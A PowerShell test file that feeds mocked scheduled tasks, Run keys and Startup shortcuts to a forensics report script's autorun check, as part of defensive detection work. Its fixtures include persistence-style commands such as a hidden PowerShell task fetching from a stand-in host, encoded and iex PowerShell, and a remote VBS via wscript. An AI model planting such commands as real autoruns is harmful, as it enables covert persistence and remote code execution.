# Check of the autorun part of Forensics-Report.ps1 with stand-in tasks and registry keys: a task under \Microsoft\ that starts a program from
# elsewhere is listed, with its start time; Run values named PS... and other users' Run keys are listed; a Startup shortcut shows its target.
# Run: powershell -ExecutionPolicy Bypass -File .\tests\Test-ReportAutoruns.ps1   (writes a few files under TEMP)
param([string]$Report = (Join-Path (Split-Path $PSScriptRoot) 'Forensics-Report.ps1'))
if ($env:OS -ne 'Windows_NT') { 'skipped: needs Windows'; return }
. "$PSScriptRoot\lib\ReportParts.ps1" $Report
function New-Trig($Kind, $More = @{}) { [pscustomobject](@{ CimClass = [pscustomobject]@{ CimClassName = "MSFT_Task${Kind}Trigger" } } + $More) }
function New-Task($Path, $Name, $Exe, $Arg, $Trig) { [pscustomobject]@{ TaskPath = $Path; TaskName = $Name; Actions = @([pscustomobject]@{ Execute = $Exe; Arguments = $Arg }); Triggers = @($Trig); Principal = [pscustomobject]@{ UserId = 'SYSTEM'; RunLevel = 'Highest' } } }
$tasks = @(
    (New-Task '\' 'Nightly' 'C:\ProgramData\x\n.exe' '' (New-Trig 'Daily' @{ StartBoundary = '2026-01-05T03:15:00'; DaysInterval = 2; Repetition = [pscustomobject]@{ Interval = 'PT15M' } })),
    (New-Task '\Microsoft\Windows\Maps\' 'MapsSyncHelper' 'C:\ProgramData\x\sync.exe' '-l 4000' (New-Trig 'Weekly' @{ DaysOfWeek = 34 })),
    (New-Task '\Microsoft\Windows\Defrag\' 'ScheduledDefragExample' '%windir%\system32\defrag.exe' '-c -h' (New-Trig 'Logon')),
    (New-Task '\Microsoft\Windows\Example\' 'InlineExample' 'powershell.exe' '-w hidden -c "iwr files.example.org"' (New-Trig 'Boot')),
    (New-Task '\Microsoft\Windows\Example\' 'ComPart' $null $null (New-Trig 'Boot')))
function Get-ScheduledTask { $tasks }
# The part of the summary that lists tasks and Run keys, as it stands in the script.
$text = [IO.File]::ReadAllText((Resolve-Path $Report))
$part = $text.Substring($text.IndexOf("W 'Scheduled tasks outside")); $part = $part.Substring(0, $part.IndexOf('# Questions ask for "the script in the all-users Startup folder"'))
function New-Key($Values) { $k = [pscustomobject]@{ V = $Values }; $k | Add-Member ScriptMethod GetValueNames { @($this.V.Keys) } -PassThru | Add-Member ScriptMethod GetValue { param($n) $this.V[$n] } -PassThru }
$sid = 'S-1-5-21-1-2-3-1001'
$keys = @{ 'Registry::HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run'                             = @{ PSUpdateHelper = 'C:\x\u.exe'; Other = 'C:\x\o.exe' }
           'Registry::HKEY_LOCAL_MACHINE\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce'             = @{ Once32 = 'C:\x\32.exe' }
           "Registry::HKEY_USERS\$sid\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run"              = @{ '1' = 'C:\x\policy.exe' } }
$root = Join-Path ([IO.Path]::GetTempPath()) "cp-auto-$PID"; [void][IO.Directory]::CreateDirectory($root)
try {
    & {
        function Get-Item($LiteralPath) { if ($keys[$LiteralPath]) { New-Key $keys[$LiteralPath] } }
        function Get-ChildItem { if ("$args" -match 'HKEY_USERS') { [pscustomobject]@{ PSChildName = $sid } } }
        function Get-ItemProperty($k) { $o = [ordered]@{}; $v = $keys[($k -replace '^HKLM:\\SOFTWARE', 'Registry::HKEY_LOCAL_MACHINE\Software')]; if ($v) { foreach ($n in $v.Keys) { $o[$n] = $v[$n] } }; [pscustomobject]$o }
        . ([scriptblock]::Create($part))
    }
    Assert ($lines -match '\\Nightly -> .*Daily start 2026-01-05T03:15:00, every 2 days, repeats every PT15M') 'the start time of a task is missing' $lines
    Assert ($lines -match '\\Maps\\MapsSyncHelper -> C:\\ProgramData\\x\\sync\.exe -l 4000 .*Weekly, on Monday Friday') 'a task under \Microsoft\ that starts a foreign program is not listed' $lines
    Assert ($lines -match 'InlineExample -> powershell') 'a task under \Microsoft\ that runs PowerShell commands is not listed' $lines
    Assert (-not ($lines -match 'ScheduledDefragExample|ComPart')) "Windows' own tasks are listed" $lines
    Assert ($lines -match '2 more under \\Microsoft\\') 'the tasks left out are not counted' $lines
    foreach ($w in 'PSUpdateHelper = C:\\x\\u\.exe', 'Other = ', 'RunOnce \(32-bit\) : Once32 = ', 'HKU .*Policies\\Explorer\\Run : 1 = C:\\x\\policy\.exe') { Assert ($lines -match $w) "Run value not listed: $w" $lines }
    $got = Invoke-Question 'At what time does the scheduled task ScheduledDefragExample run?'
    Assert ($got -match 'ScheduledDefragExample -> ') 'a task the question names is not shown' $got
    foreach ($c in 'C:\Windows\System32\cmd.exe /c C:\Users\Public\a.bat', 'C:\Windows\Temp\x.exe', 'wscript.exe \\files.example.org\s\a.vbs', '%ProgramData%\x\a.exe', 'powershell -enc QQBCAEMARABFAEYA', 'powershell -c "iex 1"', 'rundll32.exe url.dll,OpenURL http://files.example.org/a') { Assert (Test-OutsideWindows $c) "taken for Windows' own: $c" }
    foreach ($c in '%windir%\system32\rundll32.exe %windir%\system32\example.dll,Start', '"C:\Program Files\Example App\up.exe" /c', 'C:\ProgramData\Microsoft\Windows Defender\Platform\4.1\MpCmdRun.exe Scan', 'sc.exe start wuauserv', '') { Assert (-not (Test-OutsideWindows $c)) "taken for a foreign program: $c" }
    [IO.File]::WriteAllText("$root\run.bat", 'echo example job')
    $l = (New-Object -ComObject WScript.Shell).CreateShortcut("$root\job.lnk"); $l.TargetPath = "$env:windir\System32\cmd.exe"; $l.Arguments = "/c $root\run.bat"; $l.Save()
    [IO.File]::WriteAllBytes("$root\tool.exe", [byte[]](0x4D, 0x5A, 0, 1, 2, 3))
    $lines.Clear(); foreach ($f in 'job.lnk', 'run.bat', 'tool.exe') { Show-StartupFile (Get-Item -LiteralPath "$root\$f") }
    Assert ($lines -match 'job\.lnk\s+-> .*cmd\.exe /c .*run\.bat$') 'the target of a shortcut is not shown' $lines
    Assert (@($lines -match 'echo example job').Count -eq 2) 'the script behind a shortcut is not printed' $lines
    Assert ($lines -match 'tool\.exe\s+\(6 bytes\)') 'a program in Startup is printed as text' $lines
    'Autoruns: tasks under \Microsoft\, start times, PS-named and per-user Run values and shortcut targets shown'
} finally { Remove-Item -LiteralPath $root -Recurse -Force -ErrorAction SilentlyContinue }
